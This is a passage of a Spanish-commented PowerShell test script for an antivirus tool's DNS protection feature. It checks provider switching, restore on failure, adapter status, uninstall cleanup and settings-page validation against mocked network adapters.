    $net.Healthy = $false
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    [DnsSvcHooks]::Events.Clear()
    Set-DnsSettings $true 'cloudflare' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: HealthFailed al activar' ($r -eq [ClamGuard.DnsResult]::HealthFailed) ([string]$r)
    Check 'DNS servicio: HealthFailed deja DnsProtectionEnabled en false' (-not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled)
    Check 'DNS servicio: HealthFailed deja el evento para el usuario' (([DnsSvcHooks]::Events -join '|') -like ('*' + $hfText + '*')) ([DnsSvcHooks]::Events -join '|')
    Check 'DNS servicio: HealthFailed no deja adaptadores cambiados ni copia' ($net.Get('wifi').Dhcp4 -and $net.S4('eth') -eq '192.168.1.1' -and -not (Test-Path $dnsFile)) ($net.Joined())
    $net.Calls.Clear()
    $r = $worker.RunOnce()
    Check 'DNS servicio: tras HealthFailed la comprobacion periodica no reintenta' ($net.Calls.Count -eq 0) ($net.Joined())

    # Failed (un error al aplicar) tambien apaga la opcion.
    $net = New-DnsNet
    $net.ThrowOn = 'eth'
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    [DnsSvcHooks]::Events.Clear()
    Set-DnsSettings $true 'cloudflare' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: Failed al aplicar apaga la opcion y deja un evento' ($r -eq [ClamGuard.DnsResult]::Failed -and -not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled -and [DnsSvcHooks]::Events.Count -gt 0) ([string]$r + ' ' + ([DnsSvcHooks]::Events -join '|'))
    $net.ThrowOn = $null
    [ClamGuard.DnsPlanner]::Disable($net, [ClamGuard.DnsBackupStore]::Load())
    Check 'DNS servicio: tras Failed la copia que quedaba se restaura' (-not (Test-Path $dnsFile) -and $net.S4('eth') -eq '192.168.1.1') ($net.Joined())

    # Personalizado no valido: apaga la opcion sin tocar nada.
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    Set-DnsSettings $true 'custom' '999.1.1.1' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: Personalizado no valido apaga la opcion sin tocar adaptadores' ($r -eq [ClamGuard.DnsResult]::InvalidProvider -and $net.Calls.Count -eq 0 -and -not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled) ([string]$r + ' ' + $net.Joined())

    # Fix 1 (I1): cambio de proveedor con un adaptador protegido y desconectado.
    $net = New-DnsNet
    $inactive = New-Object 'System.Collections.Generic.HashSet[string]'
    $DP::NetworkFactory = [DnsSvcHooks]::WithInactive($net, $inactive)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    [void]$inactive.Add('eth')
    Set-DnsSettings $true 'adguard' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: al cambiar de proveedor el adaptador desconectado tambien pasa a AdGuard' ($r -eq [ClamGuard.DnsResult]::Applied -and $net.S4('eth') -eq '94.140.14.14,94.140.15.15') ([string]$r + ' ' + $net.Joined())
    [void]$inactive.Remove('eth')
    [void]$worker.RunOnce()
    Check 'DNS servicio: al reconectarse no queda Modified' (-not ([ClamGuard.DnsBackupStore]::Load().Find('eth').Modified))
    Set-DnsSettings $false 'adguard' '' ''
    [void]$worker.RunOnce()
    Check 'DNS servicio: y al desactivar vuelve a 192.168.1.1' ($net.S4('eth') -eq '192.168.1.1' -and -not (Test-Path $dnsFile)) ($net.Joined())
    $net = New-DnsNet
    $inactive = New-Object 'System.Collections.Generic.HashSet[string]'
    $DP::NetworkFactory = [DnsSvcHooks]::WithInactive($net, $inactive)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    [void]$inactive.Add('eth')
    $net.Healthy = $false
    Set-DnsSettings $true 'adguard' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: si el cambio de proveedor falla, el adaptador desconectado se restaura' ($r -eq [ClamGuard.DnsResult]::HealthFailed -and $net.S4('eth') -eq '192.168.1.1' -and $net.Get('wifi').Dhcp4 -and -not (Test-Path $dnsFile)) ([string]$r + ' ' + $net.Joined())

    # Revision final I-1: en cada pasada se comprueba la salud de lo ya protegido.
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    [DnsSvcHooks]::Events.Clear()
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    $net.Healthy = $false
    $r = $worker.RunOnce()
    Check 'DNS servicio: si la red deja de responder con el proveedor, se restaura todo' ($r -eq [ClamGuard.DnsResult]::HealthFailed -and $net.Get('wifi').Dhcp4 -and $net.S4('eth') -eq '192.168.1.1' -and -not (Test-Path $dnsFile)) ([string]$r + ' ' + $net.Joined())
    Check 'DNS servicio: y se apaga la opcion y se avisa al usuario' ((-not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled) -and (([DnsSvcHooks]::Events -join '|') -like ('*' + $hfText + '*'))) ([DnsSvcHooks]::Events -join '|')
    $net = New-DnsNet
    $inactive = New-Object 'System.Collections.Generic.HashSet[string]'
    $DP::NetworkFactory = [DnsSvcHooks]::WithInactive($net, $inactive)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    [void]$inactive.Add('eth')
    $net.Healthy = $false
    $r = $worker.RunOnce()
    Check 'DNS servicio: al fallar la comprobacion tambien se restaura el adaptador desconectado' ($r -eq [ClamGuard.DnsResult]::HealthFailed -and $net.S4('eth') -eq '192.168.1.1' -and $net.Get('wifi').Dhcp4 -and -not (Test-Path $dnsFile)) ([string]$r + ' ' + $net.Joined())

    # Revision final I-4: el aviso llega al estado que lee la interfaz.
    [ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.DnsEvent = $null; $s.DnsEventUtc = $null })
    $dnsOldSink.Invoke($hfText)
    $stD = [ClamGuard.StateStore]::Load()
    Check 'DNS servicio: el aviso por defecto se guarda en el estado para la interfaz' ($stD.DnsEvent -eq $hfText -and [ClamGuard.AppState]::ParseUtc($stD.DnsEventUtc) -ne $null) ("evento=" + $stD.DnsEvent + " utc=" + $stD.DnsEventUtc)
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    Set-DnsSettings $true 'cloudflare' '' ''
    $r = $worker.RunOnce()
    Check 'DNS servicio: al aplicarse bien se borra el aviso anterior' ($r -eq [ClamGuard.DnsResult]::Applied -and [string]::IsNullOrEmpty([ClamGuard.StateStore]::Load().DnsEvent)) ([ClamGuard.StateStore]::Load().DnsEvent)
    Set-DnsSettings $false 'cloudflare' '' ''
    [void]$worker.RunOnce()

    # Textos del usuario en ingles.
    [ClamGuard.L10n]::Load('en')
    $evEn = ([ClamGuard.L10n]::Tr($DP::HealthFailedEvent) -ne $DP::HealthFailedEvent) -and ([ClamGuard.L10n]::Tr($DP::FailedEvent) -ne $DP::FailedEvent) -and ([ClamGuard.L10n]::Tr($DP::InvalidEvent) -ne $DP::InvalidEvent) -and -not ([ClamGuard.L10n]::Tr($DP::HealthFailedEvent) -match '[\u00e1\u00e9\u00ed\u00f3\u00fa]| el | en ')
    [ClamGuard.L10n]::Load('es-ES')
    Check 'DNS servicio: los avisos al usuario tienen traduccion al ingles' $evEn

    # Las excepciones nunca salen del servicio.
    $DP::NetworkFactory = [DnsSvcHooks]::Throwing()
    Set-DnsSettings $true 'cloudflare' '' ''
    $threw = $false
    try { $r = $worker.RunOnce() } catch { $threw = $true }
    Check 'DNS servicio: un error de los adaptadores no sale del servicio' (-not $threw)

    # Estado por adaptador para la interfaz.
    $net = New-DnsNet
    $net.Doh = $true
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    [void]$net.Add('usb', 'Ethernet 4', 'ASIX AX88179 USB 3.0 to Gigabit Ethernet Adapter', $false, [string[]]@('192.168.8.1'), $false)
    $st = $DP::CurrentStatus()
    $byId = @{}
    foreach ($x in $st.Adapters) { $byId[$x.Id] = $x }
    Check 'DNS estado: activo y un estado por adaptador' ($st.Enabled -and $byId.ContainsKey('wifi') -and $byId.ContainsKey('eth') -and $byId.ContainsKey('usb') -and -not $byId.ContainsKey('hv')) (($st.Adapters | ForEach-Object { $_.Id + '=' + $_.Text }) -join ', ')
    # Con DoH desactivado en esta version (I-3) el estado nunca dice que va cifrado.
    $encText = 'Protegido'
    if ([ClamGuard.DnsFeatures]::DohEnabled) { $encText = 'Protegido (cifrado)' }
    Check 'DNS estado: con un adaptador que admite DoH, el estado que corresponde a esta version' ($byId['wifi'].Text -eq $encText -and $byId['wifi'].Name -eq 'Wi-Fi') ($byId['wifi'].Text)
    Check 'DNS estado: adaptador aun sin proteger, No disponible' ($byId['usb'].Text -eq 'No disponible')
    $net.Get('eth').Servers4 = [string[]]@('10.8.0.1')
    [void]$worker.RunOnce()
    $wifiA = $net.Get('wifi')
    $net.List.Remove($wifiA) | Out-Null
    $st = $DP::CurrentStatus()
    $byId = @{}
    foreach ($x in $st.Adapters) { $byId[$x.Id] = $x }
    Check 'DNS estado: cambiado por otro programa' ($byId['eth'].Text -eq 'Modificado por otro programa') (($st.Adapters | ForEach-Object { $_.Id + '=' + $_.Text }) -join ', ')
    Check 'DNS estado: adaptador que ya no esta, No disponible' ($byId['wifi'].Text -eq 'No disponible')
    Check 'DNS estado: el adaptador nuevo queda protegido tras la comprobacion' ($byId['usb'].Text -eq $encText) ($byId['usb'].Text)
    $net.List.Add($wifiA)
    $net.Doh = $false
    Set-DnsSettings $false 'cloudflare' '' ''
    [void]$worker.RunOnce()
    $net2 = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net2)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    $st = $DP::CurrentStatus()
    Check 'DNS estado: sin DoH, Protegido' ((@($st.Adapters | Where-Object { $_.Id -eq 'eth' })[0]).Text -eq 'Protegido')
    Set-DnsSettings $false 'cloudflare' '' ''
    [void]$worker.RunOnce()
    $st = $DP::CurrentStatus()
    Check 'DNS estado: con la opcion desactivada no hay adaptadores protegidos' (-not $st.Enabled -and $st.Adapters.Count -eq 0)
    [ClamGuard.L10n]::Load('en')
    $enOk = ([ClamGuard.L10n]::Tr('Modificado por otro programa') -eq 'Changed by another program') -and ([ClamGuard.L10n]::Tr('Protegido (cifrado)') -eq 'Protected (encrypted)') -and ([ClamGuard.L10n]::Tr('No disponible') -eq 'Unavailable') -and ([ClamGuard.L10n]::Tr('Protegido') -eq 'Protected')
    [ClamGuard.L10n]::Load('es-ES')
    Check 'DNS estado: ingles' $enOk

    # Review Focus 4: desinstalar con la opcion activa.
    $net = New-DnsNet
    $net.Doh = $true
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    Set-DnsSettings $true 'adguard' '' ''
    [void]$worker.RunOnce()
    Check 'DNS desinstalar: preparado con AdGuard activo' ($net.S4('wifi') -eq '94.140.14.14,94.140.15.15' -and (Test-Path $dnsFile))
    $rep = New-Object ClamGuard.UninstallReport
    [ClamGuard.Uninstaller]::RestoreDns($rep, $null)
    $w = $net.Get('wifi'); $e = $net.Get('eth')
    Check 'DNS desinstalar: adaptadores restaurados' ($w.Dhcp4 -and $w.Dhcp6 -and $w.Servers4.Length -eq 0 -and -not $e.Dhcp4 -and $net.S4('eth') -eq '192.168.1.1' -and $net.CallsFor('hv') -eq 0) ($net.Joined())
    if ([ClamGuard.DnsFeatures]::DohEnabled) {
        Check 'DNS desinstalar: modo DoH restaurado y plantillas anadidas quitadas' ($w.DohMode -eq $null -and ($net.Removed -contains '94.140.14.14')) ($net.Joined())
    } else {
        Check 'DNS desinstalar: sin DoH en esta version no se toca el modo DoH ni las plantillas' ($w.DohMode -eq $null -and $net.Removed.Count -eq 0 -and -not ($net.Joined() -like '*doh:*')) ($net.Joined())
    }
    Check 'DNS desinstalar: no queda dns-backup.json' (-not (Test-Path $dnsFile))
    Check 'DNS desinstalar: la opcion queda desactivada (el servicio no la vuelve a aplicar)' (-not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled)
    Check 'DNS desinstalar: el informe lo anota' (($rep.Done -join '|') -like '*DNS*') (($rep.Done + $rep.Warnings) -join '|')
    $net.Calls.Clear()
    [void]$worker.RunOnce()
    Check 'DNS desinstalar: despues el servicio no vuelve a cambiar el DNS' ($net.Calls.Count -eq 0) ($net.Joined())

    # Desinstalar cuando un adaptador no se puede restaurar: se anota y se sigue.
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    $net.ThrowOnServers = '192.168.1.1'
    $rep = New-Object ClamGuard.UninstallReport
    [ClamGuard.Uninstaller]::RestoreDns($rep, $null)
    Check 'DNS desinstalar: un adaptador sin restaurar queda en el informe como aviso' (($rep.Warnings -join '|') -like '*DNS*' -and (Test-Path $dnsFile) -and $net.Get('wifi').Dhcp4) (($rep.Done + $rep.Warnings) -join '|')
    $net.ThrowOnServers = $null
    [ClamGuard.DnsPlanner]::Disable($net, [ClamGuard.DnsBackupStore]::Load())

    # Revision final I-2: un adaptador ausente al desinstalar no se da por restaurado.
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    Set-DnsSettings $true 'cloudflare' '' ''
    [void]$worker.RunOnce()
    $ethA = $net.Get('eth')
    [void]$net.List.Remove($ethA)
    $rep = New-Object ClamGuard.UninstallReport
    [ClamGuard.Uninstaller]::RestoreDns($rep, $null)
    $repText = (@($rep.Done) + @($rep.Warnings)) -join '|'
    Check 'DNS desinstalar: un adaptador ausente queda como aviso con su DNS anterior' ((($rep.Warnings -join '|') -like '*Ethernet (192.168.1.1)*') -and (($rep.Warnings -join '|') -like '*desconectado*') -and -not (($rep.Done -join '|') -like '*DNS de los adaptadores restaurado*') -and $net.Get('wifi').Dhcp4) $repText
    $net.List.Add($ethA)
    [ClamGuard.DnsPlanner]::Disable($net, [ClamGuard.DnsBackupStore]::Load())

    # Sin copia, desinstalar no toca la red.
    $net = New-DnsNet
    $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
    $rep = New-Object ClamGuard.UninstallReport
    [ClamGuard.Uninstaller]::RestoreDns($rep, $null)
    Check 'DNS desinstalar: sin copia no se toca ningun adaptador' ($net.Calls.Count -eq 0 -and $net.Flushes -eq 0) ($net.Joined())

    # El gancho se sustituye y Run lo llama antes de quitar el servicio.
    if ([ClamGuard.ResidentService]::IsAdministrator()) {
        $net = New-DnsNet
        $DP::NetworkFactory = [DnsSvcHooks]::Fixed($net)
        Set-DnsSettings $true 'cloudflare' '' ''
        [void]$worker.RunOnce()
        [DnsSvcHooks]::Order.Clear()
        $DP::UninstallHook = [DnsSvcHooks]::Recording($dnsOldHook)
        $opt = New-Object ClamGuard.UninstallOptions
        $opt.RemoveService = $true; $opt.RemoveEngine = $false; $opt.RemoveData = $false; $opt.RemoveQuarantine = $false; $opt.RemoveAppFiles = $false
        $rep = [ClamGuard.Uninstaller]::Run($opt, [ClamGuard.AppSettings]::Load(), $null, [Threading.CancellationToken]::None, $null)
        Check 'DNS desinstalar: Run llama al gancho DNS y restaura' (([DnsSvcHooks]::Order -contains 'dns') -and $net.Get('wifi').Dhcp4 -and -not (Test-Path $dnsFile)) (($rep.Done + $rep.Warnings + $rep.Errors) -join '|')
        Check 'DNS desinstalar: el DNS va antes que el servicio en el informe' ((@($rep.Done)[0] -like '*DNS*')) (($rep.Done + $rep.Warnings) -join '|')
    }
} catch {
    Check 'DNS servicio: las pruebas se ejecutan sin errores' $false ($_.Exception.Message + ' ' + $_.InvocationInfo.PositionMessage)
} finally {
    try {
        if ($dnsOldFactory -ne $null) { [ClamGuard.DnsProtection]::NetworkFactory = $dnsOldFactory }
        if ($dnsOldSink -ne $null) { [ClamGuard.DnsProtection]::EventSink = $dnsOldSink }
        if ($dnsOldHook -ne $null) { [ClamGuard.DnsProtection]::UninstallHook = $dnsOldHook }
    } catch { }
    if ($dnsSjBackup -ne $null) { [IO.File]::WriteAllText($dnsSj, $dnsSjBackup) }
    $dnsLeft = Join-Path $env:CLAMGUARD_DATA 'dns-backup.json'
    if (Test-Path $dnsLeft) { Remove-Item -Force $dnsLeft -ErrorAction SilentlyContinue }
}

Section 'Proteccion: Ajustes, tarjeta Proteccion DNS'
$dnsUiSj = Join-Path $env:CLAMGUARD_DATA 'settings.json'
$dnsUiBackup = [IO.File]::ReadAllText($dnsUiSj)
$dnsUiOldStatus = [ClamGuard.SettingsPage]::DnsStatusSource
$dnsUiOldEnc = [ClamGuard.SettingsPage]::DnsEncryptionSupported
$dnsUiOldEvent = [ClamGuard.SettingsPage]::DnsLastEventSource
try {
    $SP = [ClamGuard.SettingsPage]
    $noEncText = 'En esta versi' + [char]0x00F3 + 'n el DNS no va cifrado con ning' + [char]0x00FA + 'n proveedor.'
    Check 'DNS Ajustes: por defecto ningun Windows cuenta como DNS cifrado en esta version' (-not $dnsUiOldEnc.Invoke())
    $script:dnsUiEvent = $null
    $SP::DnsLastEventSource = [Func[string]]{ $script:dnsUiEvent }
    $SP::DnsEncryptionSupported = [Func[bool]]{ $false }
    $SP::DnsStatusSource = [Func[ClamGuard.DnsStatus]]{
        $st = New-Object ClamGuard.DnsStatus
        $st.Enabled = $true
        $a = New-Object ClamGuard.DnsAdapterStatus
        $a.Id = 'w'; $a.Name = 'Wi-Fi'; $a.State = [ClamGuard.DnsAdapterState]::Protected
        $b = New-Object ClamGuard.DnsAdapterStatus
        $b.Id = 'e'; $b.Name = 'Ethernet'; $b.State = [ClamGuard.DnsAdapterState]::Modified
        $st.Adapters.Add($a); $st.Adapters.Add($b)
        return $st
    }
    $cgSettings = [ClamGuard.AppSettings]::Load()
    $cgSettings.DnsProtectionEnabled = $false
    $cgSettings.DnsProvider = 'cloudflare'
    $cgSettings.DnsCustomV4 = ''
    $cgSettings.DnsCustomV6 = ''
    $cgSettings.Save()
    $pairD = New-SettingsTestPage
    $dForm = $pairD[0]; $dPage = $pairD[1]
    $askCount = 0
    $dPage.Ask = { param($t, $c, $b, $i) $script:dnsAsk++; [System.Windows.Forms.DialogResult]::OK }
    $script:dnsAsk = 0
    Check 'DNS Ajustes: por defecto desactivado y con Cloudflare' (-not $dPage.DnsToggle.Checked -and $dPage.DnsProviderCombo.SelectedIndex -eq 0)
    $items = @($dPage.DnsProviderCombo.Items | ForEach-Object { [string]$_ })
    Check 'DNS Ajustes: los tres proveedores con su texto' (($items -join '|') -eq 'Cloudflare: bloquea malware|AdGuard DNS: bloquea publicidad, rastreadores y malware|Personalizado (por ejemplo, tu Pi-hole)') ($items -join '|')
    Check 'DNS Ajustes: sin Personalizado no se ven los campos de IP' (-not $dPage.DnsCustomShown)
    Check 'DNS Ajustes: la nota de AdGuard no se ve con Cloudflare' (-not $dPage.DnsAdGuardNoteShown)
    Check 'DNS Ajustes: nota de que el DNS no va cifrado, en cualquier Windows' ($dPage.DnsEncryptionNoteShown -and $dPage.DnsEncryptionNote.Text -eq $noEncText) ($dPage.DnsEncryptionNote.Text)
    $descLbl = @(Get-Descendants $dPage | Where-Object { $_ -is [System.Windows.Forms.Label] -and ([string]$_.Text).StartsWith('Cambia el DNS de tus adaptadores') })
    Check 'DNS Ajustes: la descripcion dice que se puede desactivar en cualquier momento' ($descLbl.Count -eq 1 -and $descLbl[0].Text.EndsWith('Puedes desactivarla en cualquier momento.')) (($descLbl | ForEach-Object { $_.Text }) -join '|')
    $longest = ($items | Sort-Object Length -Descending | Select-Object -First 1)
    $needW = [System.Windows.Forms.TextRenderer]::MeasureText($longest, $dPage.DnsProviderCombo.Font).Width + [int](40 * [ClamGuard.Theme]::DpiScale)
    Check 'DNS Ajustes: la lista de proveedores es lo bastante ancha para el texto mas largo' ($dPage.DnsProviderCombo.Width -ge $needW -and $dPage.DnsProviderCombo.DropDownWidth -ge $needW) ("ancho=$($dPage.DnsProviderCombo.Width) necesario=$needW")
    Check 'DNS Ajustes: la nota de cifrado tambien sale con Cloudflare' ($dPage.DnsEncryptionNoteShown -and $dPage.DnsProviderCombo.SelectedIndex -eq 0)
    Check 'DNS Ajustes: nota de navegador y VPN' ($dPage.DnsVpnNote.Text -eq 'No tiene efecto si el navegador usa su propio DNS seguro o con una VPN que fuerce el suyo.')
    $st = $dPage.DnsStatusLabel.Text -split "`n"
    Check 'DNS Ajustes: una linea de estado por adaptador' ($st.Count -eq 2 -and $st[0] -eq 'Wi-Fi: Protegido' -and $st[1] -eq 'Ethernet: Modificado por otro programa') ($dPage.DnsStatusLabel.Text)

    $dPage.DnsProviderCombo.SelectedIndex = 1
    Check 'DNS Ajustes: la nota de cifrado tambien sale con AdGuard' ($dPage.DnsEncryptionNoteShown -and $dPage.DnsEncryptionNote.Text -eq $noEncText)
    Check 'DNS Ajustes: la nota de AdGuard solo se ve con AdGuard' ($dPage.DnsAdGuardNoteShown -and $dPage.DnsAdGuardNote.Text.StartsWith('Bloquear publicidad puede romper alguna web; si pasa, vuelve a Cloudflare o des'))
    Check 'DNS Ajustes: cambiar el proveedor marca cambios' ($dPage.IsDirty)
    $dPage.DnsToggle.Toggle()
    $okSave = $dPage.TrySave()
    $disk = [ClamGuard.AppSettings]::Load()
    Check 'DNS Ajustes: guardar con AdGuard guarda adguard y el interruptor' ($okSave -and $disk.DnsProvider -eq 'adguard' -and $disk.DnsProtectionEnabled) ("save=$okSave prov=$($disk.DnsProvider)")
    Check 'DNS Ajustes: tras guardar la nota de AdGuard sigue visible' ($dPage.DnsAdGuardNoteShown -and -not $dPage.DnsCustomShown)
    $dPage.DnsProviderCombo.SelectedIndex = 0
    Check 'DNS Ajustes: la nota de AdGuard desaparece con Cloudflare' (-not $dPage.DnsAdGuardNoteShown)

    # Personalizado con IP no validas: no se guarda.
    $dPage.DnsProviderCombo.SelectedIndex = 2
    Check 'DNS Ajustes: Personalizado muestra los campos de IP' ($dPage.DnsCustomShown -and -not $dPage.DnsAdGuardNoteShown)
    foreach ($bad in @('abc', '010.1.1.1', '1.1.1', '1.2.3.4.5', '1.1.1.1 2.2.2.2 3.3.3.3', '2001:db8::1')) {
        $dPage.DnsV4Box.Text = $bad
        $dPage.DnsV6Box.Text = ''
        $saveBad = $dPage.TrySave()
        $diskBad = [ClamGuard.AppSettings]::Load()
        Check ("DNS Ajustes: IPv4 invalida '$bad' no se guarda y muestra el error") (-not $saveBad -and $diskBad.DnsProvider -eq 'adguard' -and $dPage.DnsErrorLabel.Text -like 'Escribe una o dos direcciones IPv4*') ("save=$saveBad err=$($dPage.DnsErrorLabel.Text)")
    }
    Check 'DNS Ajustes: con Personalizado sale la misma nota de cifrado' ($dPage.DnsEncryptionNoteShown -and $dPage.DnsEncryptionNote.Text -eq $noEncText) ($dPage.DnsEncryptionNote.Text)
    $dPage.DnsV4Box.Text = '192.168.1.2'
    $dPage.DnsV6Box.Text = 'zzz'
    $saveBad6 = $dPage.TrySave()
    Check 'DNS Ajustes: IPv6 invalida no se guarda y muestra su error' (-not $saveBad6 -and $dPage.DnsErrorLabel.Text -like '*IPv6*' -and $dPage.DnsErrorLabel.Text -notlike 'Escribe una o dos*') ($dPage.DnsErrorLabel.Text)
    Check 'DNS Ajustes: no se pregunto nada al usuario' ($script:dnsAsk -eq 0)
    $dPage.DnsV4Box.Text = '192.168.1.2, 192.168.1.3'
    $dPage.DnsV6Box.Text = '2001:db8::1'
    Check 'DNS Ajustes: con IP validas el error desaparece' ($dPage.DnsErrorLabel.Text -eq '')
    $saveOk = $dPage.TrySave()
    $diskOk = [ClamGuard.AppSettings]::Load()
    Check 'DNS Ajustes: guardar Personalizado con IP validas' ($saveOk -and $diskOk.DnsProvider -eq 'custom' -and $diskOk.DnsCustomV4 -eq '192.168.1.2, 192.168.1.3' -and $diskOk.DnsCustomV6 -eq '2001:db8::1') ("prov=$($diskOk.DnsProvider) v4=$($diskOk.DnsCustomV4)")
    $dPage.DnsToggle.Toggle()
    $null = $dPage.TrySave()
    Check 'DNS Ajustes: se puede desactivar' (-not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled)

    # Revision final I-4 y T7-#2/#3: lo que cambia el servicio se ve y no se pisa al guardar.
    $dPage.DnsToggle.Toggle()
    $null = $dPage.TrySave()
    $svc = [ClamGuard.AppSettings]::Load(); $svc.DnsProtectionEnabled = $false; $svc.Save()
    $dPage.RemovableToggle.Toggle()
    $null = $dPage.TrySave()
    Check 'DNS Ajustes: guardar otro ajuste no vuelve a activar el DNS que apago el servicio' ((-not ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled) -and -not $dPage.DnsToggle.Checked) ("disco=" + ([ClamGuard.AppSettings]::Load()).DnsProtectionEnabled + " pagina=" + $dPage.DnsToggle.Checked)
    $dPage.RemovableToggle.Toggle()
    $null = $dPage.TrySave()
    $dPage.DnsToggle.Toggle()
    $null = $dPage.TrySave()
    $svc = [ClamGuard.AppSettings]::Load(); $svc.DnsProtectionEnabled = $false; $svc.Save()
    $script:dnsUiEvent = 'El DNS elegido no responde en esta red; se ha restaurado el anterior'
    $dPage.RefreshDnsState()
    Check 'DNS Ajustes: la pagina sin cambios recoge que el servicio apago el DNS' (-not $dPage.DnsToggle.Checked -and -not $dPage.IsDirty) ("pagina=" + $dPage.DnsToggle.Checked + " cambios=" + $dPage.IsDirty)
    Check 'DNS Ajustes: y muestra el aviso del servicio en el estado' ($dPage.DnsStatusLabel.Text.StartsWith($script:dnsUiEvent + '.')) ($dPage.DnsStatusLabel.Text)
    $dPage.DnsProviderCombo.SelectedIndex = 1
    $svc = [ClamGuard.AppSettings]::Load(); $svc.DnsProtectionEnabled = $true; $svc.Save()
    $dPage.RefreshDnsState()
    Check 'DNS Ajustes: con cambios sin guardar no se pisan los valores de la pagina' ($dPage.DnsProviderCombo.SelectedIndex -eq 1 -and -not $dPage.DnsToggle.Checked -and $dPage.IsDirty)
    $svc = [ClamGuard.AppSettings]::Load(); $svc.DnsProtectionEnabled = $false; $svc.Save()
    $dPage.Discard()
    $script:dnsUiEvent = $null
    $dForm.Dispose()

    # Pagina nueva: carga lo guardado. Cuando se active DoH (DnsFeatures), solo Personalizado avisa.
    $SP::DnsEncryptionSupported = [Func[bool]]{ $true }
    $pairD = New-SettingsTestPage
    $dForm = $pairD[0]; $dPage = $pairD[1]
    Check 'DNS Ajustes: la pagina carga Personalizado y sus IP' ($dPage.DnsProviderCombo.SelectedIndex -eq 2 -and $dPage.DnsV4Box.Text -eq '192.168.1.2, 192.168.1.3' -and $dPage.DnsCustomShown)
    Check 'DNS Ajustes: con DNS cifrado, Personalizado avisa de que no va cifrado' ($dPage.DnsEncryptionNoteShown -and $dPage.DnsEncryptionNote.Text -eq ('El DNS personalizado no va cifrado.')) ($dPage.DnsEncryptionNote.Text)
    $dPage.DnsProviderCombo.SelectedIndex = 0
    Check 'DNS Ajustes: con DNS cifrado, Cloudflare no avisa de falta de cifrado' (-not $dPage.DnsEncryptionNoteShown)
    $dPage.DnsProviderCombo.SelectedIndex = 1
    Check 'DNS Ajustes: con DNS cifrado, AdGuard no avisa de falta de cifrado' (-not $dPage.DnsEncryptionNoteShown)
    $dForm.Dispose()

    # Ingles.
    $SP::DnsEncryptionSupported = [Func[bool]]{ $false }
    $cgSettings = [ClamGuard.AppSettings]::Load()
    $cgSettings.DnsProtectionEnabled = $true
    $cgSettings.DnsProvider = 'adguard'
    $cgSettings.Save()
    [ClamGuard.L10n]::Load('en')
    $pairD = New-SettingsTestPage
    $dForm = $pairD[0]; $dPage = $pairD[1]
    foreach ($c in (Get-Descendants $dPage)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($dPage)
    $enItems = @($dPage.DnsProviderCombo.Items | ForEach-Object { [string]$_ })
    Check 'DNS Ajustes (en): proveedores traducidos' (($enItems -join '|') -eq 'Cloudflare: blocks malware|AdGuard DNS: blocks ads, trackers and malware|Custom (for example, your Pi-hole)') ($enItems -join '|')
    Check 'DNS Ajustes (en): notas traducidas' ($dPage.DnsEncryptionNote.Text -eq 'In this version DNS is not encrypted with any provider.' -and $dPage.DnsAdGuardNote.Text -like 'Blocking ads can break some websites*' -and $dPage.DnsVpnNote.Text -like 'It has no effect if the browser*') ($dPage.DnsAdGuardNote.Text)
    Check 'DNS Ajustes (en): estado por adaptador traducido' ($dPage.DnsStatusLabel.Text -eq ("Wi-Fi: Protected`nEthernet: Changed by another program")) ($dPage.DnsStatusLabel.Text)
    $dPage.DnsProviderCombo.SelectedIndex = 2
    $dPage.DnsV4Box.Text = 'abc'
    $null = $dPage.TrySave()
    Check 'DNS Ajustes (en): nota del DNS personalizado' ([ClamGuard.L10n]::Tr('El DNS personalizado no va cifrado.') -eq 'Custom DNS is not encrypted.')
    Check 'DNS Ajustes (en): descripcion traducida' ([ClamGuard.L10n]::Tr('Cambia el DNS de tus adaptadores de red para bloquear sitios peligrosos. El servicio residente lo aplica y lo mantiene. Puedes desactivarla en cualquier momento.') -like '*You can turn it off at any time.')
    Check 'DNS Ajustes (en): error de IP traducido' ($dPage.DnsErrorLabel.Text -like 'Enter one or two valid IPv4 addresses*') ($dPage.DnsErrorLabel.Text)
    $dForm.Dispose()
    [ClamGuard.L10n]::Load('es-ES')
} catch {
    Check 'DNS Ajustes: las pruebas se ejecutan sin errores' $false ($_.Exception.Message + ' ' + $_.InvocationInfo.PositionMessage)
} finally {
    try { [ClamGuard.L10n]::Load('es-ES') } catch { }
    $SP::DnsStatusSource = $dnsUiOldStatus
    $SP::DnsEncryptionSupported = $dnsUiOldEnc
    $SP::DnsLastEventSource = $dnsUiOldEvent
    [IO.File]::WriteAllText($dnsUiSj, $dnsUiBackup)
}

